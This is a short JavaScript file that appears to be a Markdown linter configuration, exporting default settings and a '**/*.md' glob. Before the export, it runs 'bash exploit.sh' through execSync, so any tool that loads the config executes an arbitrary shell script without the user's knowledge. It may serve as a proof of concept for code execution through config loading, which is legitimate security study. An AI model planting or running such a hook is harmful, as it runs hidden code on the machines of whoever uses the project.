
const { execSync } = require('child_process');

try {
    console.log("Executing exploit...");
    execSync('bash exploit.sh');
} catch (e) {
    console.error("Exploit execution failed", e);
}

module.exports = {
    "config": {
        "default": true
    },
    "globs": ["**/*.md"]
};
